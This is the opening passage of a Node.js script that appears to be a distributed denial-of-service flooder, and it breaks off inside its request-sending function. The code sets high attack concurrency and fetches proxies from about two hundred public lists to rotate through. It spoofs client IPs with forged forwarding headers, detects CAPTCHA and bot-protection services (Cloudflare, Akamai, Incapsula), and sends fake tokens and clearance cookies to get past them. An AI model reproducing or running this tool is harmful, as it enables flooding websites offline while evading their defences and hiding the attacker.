const http = require("http");
const https = require("https");
const url = require("url");
const fs = require("fs");
const path = require("path");
const tls = require("tls");
const net = require("net");
const crypto = require("crypto");

const CONCURRENT_ATTACKS = 200;
const SECOND_WAVE_ATTACKS = 50;
const ATTACK_DELAY = 1;
const MAX_REPEATS = 3000;

const STATE = { running: true };

let requestCounter = 0;
let successfulRequests = 0;
let failedRequests = 0;
let foundUrls = [];
let proxyList = [];
let currentProxyIndex = 0;

const CAPTCHA_BYPASS_METHODS = {
  RECAPTCHA_V2: "RECAPTCHA_V2",
  RECAPTCHA_V3: "RECAPTCHA_V3",
  HCAPTCHA: "HCAPTCHA",
  CLOUDFLARE: "CLOUDFLARE",
  AKAMAI: "AKAMAI",
  INCAPSULA: "INCAPSULA",
};

const USER_AGENTS = [
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
  "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Edg/124.0.0.0",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 OPR/110.0.0.0",
];

const proxySource = [
  "https://raw.githubusercontent.com/zevtyardt/proxy-list/main/all.txt",
  "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/socks5.txt",
  "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/socks4.txt",
  "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/proxy.txt",
  "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/https.txt",
  "https://raw.githubusercontent.com/Zaeem20/FREE_PROXIES_LIST/master/http.txt",
  "https://raw.githubusercontent.com/yogendratamang48/ProxyList/master/proxies.txt",
  "https://raw.githubusercontent.com/yemixzy/proxy-list/master/proxies.txt",
  "https://raw.githubusercontent.com/yemixzy/proxy-list/main/proxies/unchecked.txt",
  "https://raw.githubusercontent.com/Vann-Dev/proxy-list/main/proxies/socks5.txt",
  "https://raw.githubusercontent.com/Vann-Dev/proxy-list/main/proxies/socks4.txt",
  "https://raw.githubusercontent.com/Vann-Dev/proxy-list/main/proxies/https.txt",
  "https://raw.githubusercontent.com/Vann-Dev/proxy-list/main/proxies/http.txt",
  "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/socks5.txt",
  "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/socks4.txt",
  "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/proxylist.txt",
  "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/https.txt",
  "https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/http.txt",
  "https://raw.githubusercontent.com/UptimerBot/proxy-list/main/proxies/socks5.txt",
  "https://raw.githubusercontent.com/UptimerBot/proxy-list/main/proxies/socks4.txt",
  "https://raw.githubusercontent.com/UptimerBot/proxy-list/main/proxies/http.txt",
  "https://raw.githubusercontent.com/tuanminpay/live-proxy/master/socks5.txt",
  "https://raw.githubusercontent.com/TuanMinPay/live-proxy/master/socks5.txt",
  "https://raw.githubusercontent.com/tuanminpay/live-proxy/master/socks4.txt",
  "https://raw.githubusercontent.com/TuanMinPay/live-proxy/master/socks4.txt",
  "https://raw.githubusercontent.com/tuanminpay/live-proxy/master/http.txt",
  "https://raw.githubusercontent.com/TuanMinPay/live-proxy/master/http.txt",
  "https://raw.githubusercontent.com/tuanminpay/live-proxy/master/all.txt",
  "https://raw.githubusercontent.com/TuanMinPay/live-proxy/master/all.txt",
  "https://raw.githubusercontent.com/Tsprnay/Proxy-lists/master/proxies/https.txt",
  "https://raw.githubusercontent.com/Tsprnay/Proxy-lists/master/proxies/http.txt",
  "https://raw.githubusercontent.com/Tsprnay/Proxy-lists/master/proxies/all.txt",
  "https://raw.githubusercontent.com/TheSpeedX/SOCKS-List/master/socks5.txt",
  "https://raw.githubusercontent.com/TheSpeedX/SOCKS-List/master/http.txt",
  "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
  "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
  "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
  "https://raw.githubusercontent.com/sunny9577/proxy-scraper/master/proxies.txt",
  "https://raw.githubusercontent.com/sunny9577/proxy-scraper/master/generated/socks5_proxies.txt",
  "https://raw.githubusercontent.com/sunny9577/proxy-scraper/master/generated/socks4_proxies.txt",
  "https://raw.githubusercontent.com/sunny9577/proxy-scraper/master/generated/http_proxies.txt",
  "https://raw.githubusercontent.com/sunny9577/proxy-scraper/main/proxies.txt",
  "https://raw.githubusercontent.com/sunny9577/proxy-scraper/main/generated/socks5_proxies.txt",
  "https://raw.githubusercontent.com/sunny9577/proxy-scraper/main/generated/socks4_proxies.txt",
  "https://raw.githubusercontent.com/sunny9577/proxy-scraper/main/generated/http_proxies.txt",
  "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks5.txt",
  "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/socks4.txt",
  "https://raw.githubusercontent.com/shiftytr/proxy-list/master/proxy.txt",
  "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/proxy.txt",
  "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/https.txt",
  "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
  "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/working.txt",
  "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/ultrafast.txt",
  "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/socks5.txt",
  "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/socks4.txt",
  "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/premium.txt",
  "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/new.txt",
  "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/http.txt",
  "https://raw.githubusercontent.com/saschazesiger/Free-Proxies/master/proxies/fast.txt",
  "https://raw.githubusercontent.com/saisuiu/Lionkings-Http-Proxys-Proxies/main/free.txt",
  "https://raw.githubusercontent.com/saisuiu/Lionkings-Http-Proxys-Proxies/main/cnfree.txt",
  "https://raw.githubusercontent.com/RX4096/proxy-list/main/online/socks5.txt",
  "https://raw.githubusercontent.com/RX4096/proxy-list/main/online/socks4.txt",
  "https://raw.githubusercontent.com/RX4096/proxy-list/main/online/https.txt",
  "https://raw.githubusercontent.com/RX4096/proxy-list/main/online/http.txt",
  "https://raw.githubusercontent.com/rx443/proxy-list/main/online/https.txt",
  "https://raw.githubusercontent.com/rx443/proxy-list/main/online/http.txt",
  "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS5_RAW.txt",
  "https://raw.githubusercontent.com/roosterkid/openproxylist/main/SOCKS4_RAW.txt",
  "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
  "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTP_RAW.txt",
  "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies_anonymous/socks5.txt",
  "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies_anonymous/socks4.txt",
  "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies_anonymous/http.txt",
  "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/socks5.txt",
  "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/socks4.txt",
  "https://raw.githubusercontent.com/rdavydov/proxy-list/main/proxies/http.txt",
  "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks5.txt",
  "https://raw.githubusercontent.com/prxchk/proxy-list/main/socks4.txt",
  "https://raw.githubusercontent.com/prxchk/proxy-list/main/https.txt",
  "https://raw.githubusercontent.com/prxchk/proxy-list/main/http.txt",
  "https://raw.githubusercontent.com/prxchk/proxy-list/main/all.txt",
  "https://raw.githubusercontent.com/ProxyScraper/ProxyScraper/main/socks5.txt",
  "https://raw.githubusercontent.com/ProxyScraper/ProxyScraper/main/socks4.txt",
  "https://raw.githubusercontent.com/ProxyScraper/ProxyScraper/main/http.txt",
  "https://raw.githubusercontent.com/proxylist-to/proxy-list/main/socks5.txt",
  "https://raw.githubusercontent.com/proxylist-to/proxy-list/main/socks4.txt",
  "https://raw.githubusercontent.com/proxylist-to/proxy-list/main/http.txt",
  "https://raw.githubusercontent.com/proxy4parsing/proxy-list/main/https.txt",
  "https://raw.githubusercontent.com/proxy4parsing/proxy-list/main/http.txt",
  "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/http/data.txt",
  "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/all/data.txt",
  "https://raw.githubusercontent.com/opsxcq/proxy-list/master/list.txt",
  "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/xResults/RAW.txt",
  "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/xResults/old-data/Proxies.txt",
  "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/socks5/socks5.txt",
  "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/socks4/socks4.txt",
  "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/https/https.txt",
  "https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/http/http.txt",
  "https://raw.githubusercontent.com/ObcbO/getproxy/master/socks5.txt",
  "https://raw.githubusercontent.com/ObcbO/getproxy/master/socks4.txt",
  "https://raw.githubusercontent.com/ObcbO/getproxy/master/https.txt",
  "https://raw.githubusercontent.com/ObcbO/getproxy/master/http.txt",
  "https://raw.githubusercontent.com/ObcbO/getproxy/master/file/socks5.txt",
  "https://raw.githubusercontent.com/ObcbO/getproxy/master/file/socks4.txt",
  "https://raw.githubusercontent.com/ObcbO/getproxy/master/file/https.txt",
  "https://raw.githubusercontent.com/ObcbO/getproxy/master/file/http.txt",
  "https://raw.githubusercontent.com/mython-dev/free-proxy-4000/main/proxy-4000.txt",
  "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/socks5.txt",
  "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/socks4.txt",
  "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/https.txt",
  "https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/http.txt",
  "https://raw.githubusercontent.com/mrMarble/proxy-list/main/all.txt",
  "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies_anonymous/socks5.txt",
  "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies_anonymous/socks4.txt",
  "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies_anonymous/http.txt",
  "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt",
  "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks4.txt",
  "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/https.txt",
  "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
  "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks5.txt",
  "https://raw.githubusercontent.com/mmpx12/proxy-list/master/socks4.txt",
  "https://raw.githubusercontent.com/mmpx12/proxy-list/master/https.txt",
  "https://raw.githubusercontent.com/mmpx12/proxy-list/master/http.txt",
  "https://raw.githubusercontent.com/miyukii-chan/proxy-list/master/proxies/http.txt",
  "https://raw.githubusercontent.com/mertguvencli/http-proxy-list/main/proxy-list/data.txt",
  "https://raw.githubusercontent.com/manuGMG/proxy-365/main/SOCKS5.txt",
  "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies.txt",
  "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-socks5.txt",
  "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-socks4.txt",
  "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-https.txt",
  "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-http.txt",
  "https://raw.githubusercontent.com/j0rd1s3rr4n0/api/main/proxy/http.txt",
  "https://raw.githubusercontent.com/ItzRazvyy/ProxyList/main/socks5.txt",
  "https://raw.githubusercontent.com/ItzRazvyy/ProxyList/main/socks4.txt",
  "https://raw.githubusercontent.com/ItzRazvyy/ProxyList/main/https.txt",
  "https://raw.githubusercontent.com/ItzRazvyy/ProxyList/main/http.txt",
  "https://raw.githubusercontent.com/im-razvan/proxy_list/main/socks5",
  "https://raw.githubusercontent.com/im-razvan/proxy_list/main/http.txt",
  "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/socks5.txt",
  "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/socks4.txt",
  "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/https.txt",
  "https://raw.githubusercontent.com/HyperBeats/proxy-list/main/http.txt",
  "https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt",
  "https://raw.githubusercontent.com/hendrikbgr/Free-Proxy-Repo/master/proxy_list.txt",
  "https://raw.githubusercontent.com/fate0/proxylist/master/proxy.list",
  "https://raw.githubusercontent.com/fahimscirex/proxybd/master/proxylist/socks4.txt",
  "https://raw.githubusercontent.com/fahimscirex/proxybd/master/proxylist/http.txt",
  "https://raw.githubusercontent.com/ErcinDedeoglu/proxies/main/proxies/socks5.txt",
  "https://raw.githubusercontent.com/ErcinDedeoglu/proxies/main/proxies/socks4.txt",
  "https://raw.githubusercontent.com/ErcinDedeoglu/proxies/main/proxies/https.txt",
  "https://raw.githubusercontent.com/ErcinDedeoglu/proxies/main/proxies/http.txt",
  "https://raw.githubusercontent.com/enseitankado/proxine/main/proxy/socks5.txt",
  "https://raw.githubusercontent.com/enseitankado/proxine/main/proxy/socks4.txt",
  "https://raw.githubusercontent.com/enseitankado/proxine/main/proxy/https.txt",
  "https://raw.githubusercontent.com/enseitankado/proxine/main/proxy/http.txt",
  "https://raw.githubusercontent.com/elliottophellia/yakumo/master/results/socks5/global/socks5_checked.txt",
  "https://raw.githubusercontent.com/elliottophellia/yakumo/master/results/socks4/global/socks4_checked.txt",
  "https://raw.githubusercontent.com/elliottophellia/yakumo/master/results/mix_checked.txt",
  "https://raw.githubusercontent.com/elliottophellia/yakumo/master/results/http/global/http_checked.txt",
  "https://raw.githubusercontent.com/dunno10-a/proxy/main/proxies/socks5.txt",
  "https://raw.githubusercontent.com/dunno10-a/proxy/main/proxies/socks4.txt",
  "https://raw.githubusercontent.com/dunno10-a/proxy/main/proxies/https.txt",
  "https://raw.githubusercontent.com/dunno10-a/proxy/main/proxies/http.txt",
  "https://raw.githubusercontent.com/dunno10-a/proxy/main/proxies/all.txt",
  "https://raw.githubusercontent.com/Daesrock/XenProxy/main/socks5.txt",
  "https://raw.githubusercontent.com/Daesrock/XenProxy/main/socks4.txt",
  "https://raw.githubusercontent.com/Daesrock/XenProxy/main/proxylist.txt",
  "https://raw.githubusercontent.com/Daesrock/XenProxy/main/https.txt",
  "https://raw.githubusercontent.com/crackmag/proxylist/proxy/proxy.list",
  "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list.txt",
  "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
  "https://raw.githubusercontent.com/casals-ar/proxy-list/main/socks5",
  "https://raw.githubusercontent.com/casals-ar/proxy-list/main/socks4",
  "https://raw.githubusercontent.com/casals-ar/proxy-list/main/https",
  "https://raw.githubusercontent.com/casals-ar/proxy-list/main/http",
  "https://raw.githubusercontent.com/caliphdev/Proxy-List/master/http.txt",
  "https://raw.githubusercontent.com/caliphdev/Proxy-List/main/socks5.txt",
  "https://raw.githubusercontent.com/caliphdev/Proxy-List/main/http.txt",
  "https://raw.githubusercontent.com/BreakingTechFr/Proxy_Free/main/proxies/socks5.txt",
  "https://raw.githubusercontent.com/BreakingTechFr/Proxy_Free/main/proxies/socks4.txt",
  "https://raw.githubusercontent.com/BreakingTechFr/Proxy_Free/main/proxies/https.txt",
  "https://raw.githubusercontent.com/BreakingTechFr/Proxy_Free/main/proxies/http.txt",
  "https://raw.githubusercontent.com/BreakingTechFr/Proxy_Free/main/proxies/all.txt",
  "https://raw.githubusercontent.com/BlackCage/Proxy-Scraper-and-Verifier/main/Proxies/Not_Processed/proxies.txt",
  "https://raw.githubusercontent.com/berkay-digital/Proxy-Scraper/main/proxies.txt",
  "https://raw.githubusercontent.com/B4RC0DE-TM/proxy-list/main/HTTP.txt",
  "https://raw.githubusercontent.com/aslisk/proxyhttps/main/https.txt",
  "https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/socks5_proxies.txt",
  "https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/socks4_proxies.txt",
  "https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/https_proxies.txt",
  "https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/http_proxies.txt",
  "https://raw.githubusercontent.com/andigwandi/free-proxy/main/proxy_list.txt",
  "https://raw.githubusercontent.com/almroot/proxylist/master/list.txt",
  "https://raw.githubusercontent.com/ALIILAPRO/Proxy/main/socks5.txt",
  "https://raw.githubusercontent.com/ALIILAPRO/Proxy/main/http.txt",
  "https://raw.githubusercontent.com/a2u/free-proxy-list/master/free-proxy-list.txt",
  "https://openproxylist.xyz/socks5.txt",
  "https://openproxylist.xyz/socks4.txt",
  "https://openproxylist.xyz/https.txt",
  "https://openproxylist.xyz/http.txt",
  "https://naawy.com/api/public/proxylist/getList/?proxyType=socks5&format=txt",
  "https://naawy.com/api/public/proxylist/getList/?proxyType=socks4&format=txt",
  "https://naawy.com/api/public/proxylist/getList/?proxyType=https&format=txt",
  "https://naawy.com/api/public/proxylist/getList/?proxyType=http&format=txt",
  "https://multiproxy.org/txt_all/proxy.txt",
  "https://api.openproxylist.xyz/socks5.txt",
  "https://api.openproxylist.xyz/socks4.txt",
  "https://api.openproxylist.xyz/http.txt",
  "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=anonymous",
  "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
  "https://api.proxyscrape.com/v2/?request=displayproxies",
  "https://api.proxyscrape.com/?request=getproxies&proxytype=http&timeout=10000&country=all&ssl=all&anonymity=all",
  "https://api.proxyscrape.com/?request=displayproxies&proxytype=http",
];

async function loadProxies() {
  if (fs.existsSync("proxy.txt")) {
    try {
      const proxyData = fs.readFileSync("proxy.txt", "utf-8");
      const lines = proxyData.split("\n");
      lines.forEach((line) => {
        const trimmed = line.trim();
        if (
          trimmed &&
          !trimmed.startsWith("#") &&
          !proxyList.includes(trimmed)
        ) {
          proxyList.push(trimmed);
        }
      });
      console.log(`🔥 Loaded ${proxyList.length} proxies from proxy.txt`);
    } catch (e) {
      console.log("⚠️ Failed to load proxy.txt");
    }
  }

  if (proxyList.length < 1000) {
    try {
      const randomSource =
        proxySource[Math.floor(Math.random() * proxySource.length)];
      const data = await new Promise((resolve) => {
        https
          .get(randomSource, (res) => {
            let data = "";
            res.on("data", (chunk) => (data += chunk));
            res.on("end", () => resolve(data));
          })
          .on("error", () => resolve(""));
      });

      if (data) {
        const lines = data.split("\n");
        let count = 0;
        lines.forEach((line) => {
          const trimmed = line.trim();
          if (
            trimmed &&
            !trimmed.startsWith("#") &&
            !proxyList.includes(trimmed)
          ) {
            proxyList.push(trimmed);
            count++;
          }
        });
        console.log(
          `🔥 Fetched ${count} proxies from web (Total: ${proxyList.length})`,
        );
      }
    } catch (e) {}
  }

  if (proxyList.length === 0) {
    proxyList = ["direct"];
    console.log("⚠️ No proxies loaded, using direct connection");
  }
}

function getNextProxy() {
  if (proxyList.length === 0) return "direct";
  currentProxyIndex = (currentProxyIndex + 1) % proxyList.length;
  return proxyList[currentProxyIndex];
}

function showStats() {
  console.log(
    `\x1b[1m\x1b[32m🔥 Stats: Req ${requestCounter} | OK ${successfulRequests} | FAIL ${failedRequests} | Found ${foundUrls.length} URLs\x1b[0m`,
  );
}

const flooder = {
  randomUA: () => USER_AGENTS[Math.floor(Math.random() * USER_AGENTS.length)],

  randomSpoof: () =>
    `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`,

  generateRandomIPHeaders: () => {
    const ip1 = `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
    const ip2 = `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
    const ip3 = `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;
    const ip4 = `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`;

    return {
      "X-Forwarded-For": ip1,
      "X-Real-IP": ip2,
      "X-Client-IP": ip3,
      "X-Cluster-Client-IP": ip4,
      "CF-Connecting-IP": ip1,
      "True-Client-IP": ip2,
      "X-Originating-IP": ip3,
      "X-Remote-IP": ip4,
      "X-Remote-Addr": ip1,
      Forwarded: `for=${ip1}; proto=https`,
    };
  },

  generateFingerprint: () => {
    const fpVersions = [
      "98.0.4758.102",
      "99.0.4844.84",
      "100.0.4896.127",
      "101.0.4951.67",
      "102.0.5005.115",
      "103.0.5060.134",
    ];
    return fpVersions[Math.floor(Math.random() * fpVersions.length)];
  },

  generateReCaptchaToken: () => {
    const tokenLength = Math.floor(Math.random() * 100) + 300;
    let token = "";
    const chars =
      "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
    for (let i = 0; i < tokenLength; i++) {
      token += chars[Math.floor(Math.random() * chars.length)];
    }
    return token;
  },

  generateHCaptchaToken: () => {
    const tokenLength = Math.floor(Math.random() * 50) + 150;
    let token = "";
    const chars = "abcdef0123456789";
    for (let i = 0; i < tokenLength; i++) {
      token += chars[Math.floor(Math.random() * chars.length)];
    }
    return token;
  },

  generateCloudflareCookie: () => {
    const chars = "abcdef0123456789";
    let cookie = "";
    for (let i = 0; i < 64; i++) {
      cookie += chars[Math.floor(Math.random() * chars.length)];
    }
    return `__cf_bm=${cookie}`;
  },

  detectCaptchaType: async (parsed) => {
    try {
      const response = await new Promise((resolve) => {
        const req = https.get(
          {
            hostname: parsed.hostname,
            port: parsed.port || 443,
            path: parsed.path || "/",
            timeout: 10000,
            headers: {
              "User-Agent": USER_AGENTS[0],
              Accept:
                "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            },
            rejectUnauthorized: false,
          },
          (res) => {
            let data = "";
            res.on("data", (chunk) => (data += chunk));
            res.on("end", () => resolve({ data, headers: res.headers }));
          },
        );

        req.on("error", () => resolve({ data: null, headers: {} }));
        req.on("timeout", () => {
          req.destroy();
          resolve({ data: null, headers: {} });
        });
      });

      if (response.data) {
        const html = response.data;
        if (
          html.includes("recaptcha/api.js") ||
          html.includes("google.com/recaptcha")
        ) {
          if (html.includes("grecaptcha.execute"))
            return CAPTCHA_BYPASS_METHODS.RECAPTCHA_V3;
          return CAPTCHA_BYPASS_METHODS.RECAPTCHA_V2;
        }
        if (html.includes("hcaptcha.com") || html.includes("hcaptcha.js"))
          return CAPTCHA_BYPASS_METHODS.HCAPTCHA;
        if (response.headers["server"] === "cloudflare")
          return CAPTCHA_BYPASS_METHODS.CLOUDFLARE;
        if (response.headers["server"] === "AkamaiGHost")
          return CAPTCHA_BYPASS_METHODS.AKAMAI;
        if (
          html.includes("incapsula") ||
          response.headers["x-cdn"] === "Incapsula"
        )
          return CAPTCHA_BYPASS_METHODS.INCAPSULA;
      }
    } catch (e) {}
    return null;
  },

  createSuperTLSConnection: (hostname, port, proxy) => {
    return new Promise((resolve, reject) => {
      const createConnection = () => {
        const socket = net.connect(port || 443, hostname, () => {
          const secureContext = tls.createSecureContext({
            minVersion: "TLSv1.2",
            maxVersion: "TLSv1.3",
            ciphers: [
              "TLS_AES_256_GCM_SHA384",
              "TLS_CHACHA20_POLY1305_SHA256",
              "TLS_AES_128_GCM_SHA256",
              "ECDHE-RSA-AES256-GCM-SHA384",
              "ECDHE-RSA-AES128-GCM-SHA256",
              "ECDHE-RSA-CHACHA20-POLY1305",
              "DHE-RSA-AES256-GCM-SHA384",
              "DHE-RSA-AES128-GCM-SHA256",
            ].join(":"),
            honorCipherOrder: true,
            secureProtocol: "TLS_method",
            rejectUnauthorized: false,
          });

          const options = {
            socket: socket,
            host: hostname,
            servername: hostname,
            secureContext: secureContext,
            minVersion: "TLSv1.2",
            maxVersion: "TLSv1.3",
            ciphers: secureContext.context.ciphers,
            rejectUnauthorized: false,
          };

          const tlsSocket = tls.connect(options, () => {
            resolve(tlsSocket);
          });

          tlsSocket.on("error", reject);
          tlsSocket.setTimeout(3000, () => {
            tlsSocket.destroy();
            reject(new Error("TLS timeout"));
          });
        });

        socket.on("error", reject);
        socket.setTimeout(5000, () => {
          socket.destroy();
          reject(new Error("Connection timeout"));
        });
      };

      if (proxy && proxy !== "direct" && proxy.includes(":")) {
        const proxyParts = proxy.replace(/https?:\/\//, "").split(":");
        if (proxyParts.length >= 2) {
          const proxySocket = net.connect(
            parseInt(proxyParts[1]),
            proxyParts[0],
            () => {
              const connectRequest = `CONNECT ${hostname}:${port || 443} HTTP/1.1\r\nHost: ${hostname}:${port || 443}\r\n\r\n`;
              proxySocket.write(connectRequest);

              proxySocket.once("data", (data) => {
                if (data.toString().includes("200")) {
                  const secureContext = tls.createSecureContext({
                    minVersion: "TLSv1.2",
                    maxVersion: "TLSv1.3",
                    ciphers: [
                      "TLS_AES_256_GCM_SHA384",
                      "TLS_CHACHA20_POLY1305_SHA256",
                      "TLS_AES_128_GCM_SHA256",
                      "ECDHE-RSA-AES256-GCM-SHA384",
                      "ECDHE-RSA-AES128-GCM-SHA256",
                      "ECDHE-RSA-CHACHA20-POLY1305",
                      "DHE-RSA-AES256-GCM-SHA384",
                      "DHE-RSA-AES128-GCM-SHA256",
                    ].join(":"),
                    honorCipherOrder: true,
                    secureProtocol: "TLS_method",
                    rejectUnauthorized: false,
                  });

                  const options = {
                    socket: proxySocket,
                    host: hostname,
                    servername: hostname,
                    secureContext: secureContext,
                    minVersion: "TLSv1.2",
                    maxVersion: "TLSv1.3",
                    ciphers: secureContext.context.ciphers,
                    rejectUnauthorized: false,
                  };

                  const tlsSocket = tls.connect(options, () => {
                    resolve(tlsSocket);
                  });

                  tlsSocket.on("error", reject);
                  tlsSocket.setTimeout(3000, () => {
                    tlsSocket.destroy();
                    reject(new Error("TLS timeout"));
                  });
                } else {
                  reject(new Error("Proxy connection failed"));
                }
              });
            },
          );

          proxySocket.on("error", reject);
          proxySocket.setTimeout(5000, () => {
            proxySocket.destroy();
            reject(new Error("Proxy timeout"));
          });
        } else {
          createConnection();
        }
      } else {
        createConnection();
      }
    });
  },
};

async function sendBypassedRequest(parsed, captchaType) {
  requestCounter++;

  try {
    const proxy = getNextProxy();
    const tlsSocket = await flooder.createSuperTLSConnection(
      parsed.hostname,
      parsed.port || 443,
      proxy,
    );

    const fingerprint = flooder.generateFingerprint();
    const timestamp = Date.now();
    const visitToken = crypto.randomBytes(16).toString("hex");
    const ipHeaders = flooder.generateRandomIPHeaders();

    let captchaHeaders = "";
    let additionalCookies = "";

    switch (captchaType) {
      case CAPTCHA_BYPASS_METHODS.RECAPTCHA_V2:
        captchaHeaders = `g-recaptcha-response: ${flooder.generateReCaptchaToken()}\r\n`;
        break;
      case CAPTCHA_BYPASS_METHODS.RECAPTCHA_V3:
        captchaHeaders =
          `g-recaptcha-response: ${flooder.generateReCaptchaToken()}\r\n` +
          `g-recaptcha-action: homepage\r\n` +
          `g-recaptcha-score: 0.${Math.floor(Math.random() * 5) + 5}\r\n`;
        break;
      case CAPTCHA_BYPASS_METHODS.HCAPTCHA:
        captchaHeaders = `h-captcha-response: ${flooder.generateHCaptchaToken()}\r\n`;
        break;
      case CAPTCHA_BYPASS_METHODS.CLOUDFLARE:
        additionalCookies =
          `cf_clearance=${crypto.randomBytes(32).toString("hex")}; ` +
          `${flooder.generateCloudflareCookie()}; ` +
          `__cfduid=${crypto.randomBytes(16).toString("hex")}`;
        break;
      case CAPTCHA_BYPASS_METHODS.AKAMAI:
        additionalCookies =
          `ak_bmsc=${crypto.randomBytes(64).toString("hex")}; ` +
          `_abck=${crypto.randomBytes(40).toString("hex")}`;
        break;
      case CAPTCHA_BYPASS_METHODS.INCAPSULA:
        additionalCookies =
          `incap_ses_${Math.floor(Math.random() * 1000)}_${crypto.randomBytes(16).toString("hex")}=${crypto.randomBytes(32).toString("hex")}; ` +
